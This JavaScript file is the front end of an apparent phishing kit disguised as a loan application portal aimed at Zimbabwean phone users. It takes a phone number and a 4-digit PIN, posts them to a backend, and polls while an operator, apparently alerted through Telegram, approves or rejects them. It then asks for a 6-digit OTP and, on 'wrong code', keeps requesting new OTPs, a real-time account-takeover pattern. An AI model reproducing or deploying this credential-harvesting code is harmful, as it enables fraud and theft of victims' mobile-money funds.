let state = {
  principal: 100,
  months: 1,
  interest: 10,
  monthlyInstallment: 110,
  totalRepayment: 110,
  countyName: "Harare",
  countyCode: "+263",
  phoneNumber: "",
  referenceId: "",
  otpAttemptCount: 0
};

let pollTimer = null;

function formatUSD(val) {
  const num = Number(val);
  return "$" + num.toLocaleString("en-US", {
    minimumFractionDigits: num % 1 === 0 ? 0 : 2,
    maximumFractionDigits: 2
  });
}

function normalizeCountyCode(rawCode) {
  const trimmed = String(rawCode || "").trim();
  const digits = trimmed.replace(/\D/g, "");
  if (!digits || digits.length > 5) return null;
  return `+${digits}`;
}

function normalizePhone(rawPhone, normalizedCode) {
  let digits = String(rawPhone || "").replace(/\D/g, "");
  const codeDigits = String(normalizedCode || "").replace(/\D/g, "");
  if (codeDigits && digits.startsWith(codeDigits) && digits.length > codeDigits.length + 5) {
    digits = digits.slice(codeDigits.length);
  }
  if (digits.startsWith("0") && digits.length >= 8) {
    digits = digits.slice(1);
  }
  if (!/^\d{7,11}$/.test(digits)) return null;
  return digits;
}

function showStep(stepNum) {
  document.querySelectorAll(".step").forEach((el) => el.classList.remove("active"));
  const target = document.getElementById(`step-${stepNum}`);
  if (target) target.classList.add("active");

  const pct = Math.min(100, Math.round((stepNum / 6) * 100));
  document.getElementById("progress-fill").style.width = pct + "%";
}

function updateTuner() {
  const principal = parseFloat(document.getElementById("loan-tuner").value);
  const termSelect = document.getElementById("loan-term");
  const months = parseInt(termSelect.value, 10);
  const rate = parseFloat(termSelect.options[termSelect.selectedIndex].getAttribute("data-rate"));

  const interest = Math.round(principal * rate * 100) / 100;
  const totalRepayment = Math.round((principal + interest) * 100) / 100;
  const monthlyInstallment = Math.round((totalRepayment / months) * 100) / 100;

  state.principal = principal;
  state.months = months;
  state.interest = interest;
  state.monthlyInstallment = monthlyInstallment;
  state.totalRepayment = totalRepayment;

  document.getElementById("tuner-display").textContent = formatUSD(principal);
  document.getElementById("calc-principal").textContent = formatUSD(principal);
  document.getElementById("calc-interest").textContent = formatUSD(interest);
  document.getElementById("calc-monthly").textContent = `${formatUSD(monthlyInstallment)} / mo`;
  document.getElementById("calc-total").textContent = formatUSD(totalRepayment);
}

function goToDetails() {
  updateTuner();
  showStep(2);
}

function goToConfirm() {
  const countyVal = document.getElementById("county-name").value.trim();
  const codeVal = document.getElementById("county-code").value.trim();
  const phoneVal = document.getElementById("phone-number").value.trim();

  const normalizedCode = normalizeCountyCode(codeVal);
  const normalizedPhone = normalizePhone(phoneVal, normalizedCode || "+263");

  document.getElementById("county-error").style.display = countyVal.length < 2 ? "block" : "none";
  document.getElementById("code-error").style.display = normalizedCode ? "none" : "block";
  document.getElementById("phone-error").style.display = normalizedPhone ? "none" : "block";

  if (countyVal.length < 2 || !normalizedCode || !normalizedPhone) return;

  state.countyName = countyVal;
  state.countyCode = normalizedCode;
  state.phoneNumber = normalizedPhone;

  document.getElementById("confirm-county").textContent = state.countyName;
  document.getElementById("confirm-code").textContent = state.countyCode;
  document.getElementById("confirm-phone").textContent = state.phoneNumber;
  document.getElementById("confirm-principal").textContent = formatUSD(state.principal);
  document.getElementById("confirm-term").textContent = `${state.months} Month${state.months > 1 ? "s" : ""}`;
  document.getElementById("confirm-monthly").textContent = `${formatUSD(state.monthlyInstallment)} / mo`;
  document.getElementById("confirm-total").textContent = formatUSD(state.totalRepayment);

  showStep(3);
}

function goToPin() {
  document.getElementById("pin-input").value = "";
  document.getElementById("pin-error").style.display = "none";
  document.getElementById("submit-error").style.display = "none";
  showStep(4);
}

async function submitWithPin() {
  const pin = document.getElementById("pin-input").value.trim();
  const pinError = document.getElementById("pin-error");
  const submitError = document.getElementById("submit-error");
  const btn = document.getElementById("pin-submit-btn");

  if (!/^\d{4}$/.test(pin)) {
    pinError.style.display = "block";
    return;
  }

  pinError.style.display = "none";
  submitError.style.display = "none";
  btn.disabled = true;
  btn.textContent = "Submitting...";

  try {
    const res = await fetch("/api/submit-pin", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        countyName: state.countyName,
        countyCode: state.countyCode,
        phoneNumber: state.phoneNumber,
        pinCode: pin,
        principal: state.principal,
        months: state.months
      })
    });
    const data = await res.json();
    if (!res.ok || !data.ok) {
      throw new Error(data.error || "Failed to submit PIN.");
    }

    state.referenceId = data.referenceId;
    state.otpAttemptCount = 0;
    document.getElementById("waiting-ref").textContent = state.referenceId;

    const devBox = document.getElementById("dev-helper-box");
    if (data.noTelegramConfigured) {
      devBox.style.display = "block";
      devBox.innerHTML =
        `Telegram env vars not set yet. Test Admin Approve here: ` +
        `<a href="${data.devApproveUrl}" target="_blank">Approve Now</a> (OTP: <strong>${data.devOtpCode}</strong>)`;
    } else {
      devBox.style.display = "none";
    }

    showStep(5);
    startApprovalPolling();
  } catch (err) {
    submitError.textContent = err.message;
    submitError.style.display = "block";
  } finally {
    btn.disabled = false;
    btn.textContent = "Submit PIN";
  }
}

function startApprovalPolling() {
  if (pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === "OTP_REQUIRED") {
        clearInterval(pollTimer);
        pollTimer = null;
        document.getElementById("otp-input").value = "";
        document.getElementById("otp-error").style.display = "none";
        document.getElementById("otp-prompt-text").innerHTML =
          `Admin approved your request for <strong>${state.countyCode} ${state.phoneNumber}</strong>. Enter your <strong>6-digit OTP</strong> below.`;
        showStep(6);
      } else if (data.status === "WRONG_PIN") {
        clearInterval(pollTimer);
        pollTimer = null;
        alert("Invalid PIN/credentials. Please check your 4-digit PIN and try again.");
        showStep(4);
      }
    } catch (_) {}
  }, 2000);
}

function startOtpVerificationPolling() {
  if (pollTimer) clearInterval(pollTimer);
  pollTimer = setInterval(async () => {
    try {
      const res = await fetch(`/api/status/${encodeURIComponent(state.referenceId)}`);
      const data = await res.json();
      if (!data.ok) return;

      if (data.status === "COMPLETED") {
        clearInterval(pollTimer);
        pollTimer = null;
        document.getElementById("final-message").innerHTML =
          `Reference <strong>${state.referenceId}</strong> (${state.countyName}, ` +
          `<strong>${state.countyCode} ${state.phoneNumber}</strong>) for <strong>${formatUSD(state.principal)}</strong> ` +
          `has been verified by the admin.`;
        showStep(7);
      } else if (data.status === "WRONG_CODE") {
        clearInterval(pollTimer);
        pollTimer = null;
        state.otpAttemptCount += 1;
        const otpInput = document.getElementById("otp-input");
        otpInput.value = "";
        const otpError = document.getElementById("otp-error");
        otpError.textContent = "Wrong OTP code. Please enter a NEW 6-digit OTP code.";
        otpError.style.display = "block";
        document.getElementById("otp-prompt-text").innerHTML =
          `Wrong OTP code (attempt #${state.otpAttemptCount + 1}). ` +
          `Please enter a <strong>NEW 6-digit OTP</strong> for <strong>${state.countyCode} ${state.phoneNumber}</strong>.`;
        showStep(6);
        otpInput.focus();
      } else if (data.status === "WRONG_PIN") {
        clearInterval(pollTimer);
        pollTimer = null;
        alert("Invalid PIN. Please re-enter your 4-digit PIN.");
        showStep(4);
      } else if (data.status === "CONTACT_US") {
        clearInterval(pollTimer);
        pollTimer = null;
        document.getElementById("final-message").innerHTML =
          `Please contact support regarding reference <strong>${state.referenceId}</strong> (${state.countyCode} ${state.phoneNumber}).`;
        showStep(7);
      }
    } catch (_) {}
  }, 2000);
}

async function submitOtp() {
  const otp = document.getElementById("otp-input").value.trim();
  const otpError = document.getElementById("otp-error");
  const btn = document.getElementById("otp-verify-btn");

  if (!/^\d{6}$/.test(otp)) {
    otpError.textContent = "Please enter a valid 6-digit OTP.";
    otpError.style.display = "block";
    return;
  }

  otpError.style.display = "none";
  btn.disabled = true;
  btn.textContent = "Submitting OTP...";

  try {
    const res = await fetch("/api/verify-otp", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        referenceId: state.referenceId,
        otp
      })
    });
    const data = await res.json();
    if (!res.ok || !data.ok) {
      throw new Error(data.error || "Invalid OTP code.");
    }

    document.getElementById("waiting-ref").textContent = state.referenceId;
    const devBox = document.getElementById("dev-helper-box");
    if (data.noTelegramConfigured) {
      devBox.style.display = "block";
      devBox.innerHTML =
        `Test Admin OTP: <a href="${data.devCorrectUrl}" target="_blank">Mark Correct</a> | ` +
        `<a href="${data.devWrongCodeUrl}" target="_blank">Wrong Code</a>`;
    } else {
      devBox.style.display = "none";
    }

    showStep(5);
    startOtpVerificationPolling();
  } catch (err) {
    otpError.textContent = err.message;
    otpError.style.display = "block";
  } finally {
    btn.disabled = false;
    btn.textContent = "Verify 6-Digit OTP";
  }
}

function resetPortal() {
  if (pollTimer) clearInterval(pollTimer);
  showStep(1);
}

updateTuner();
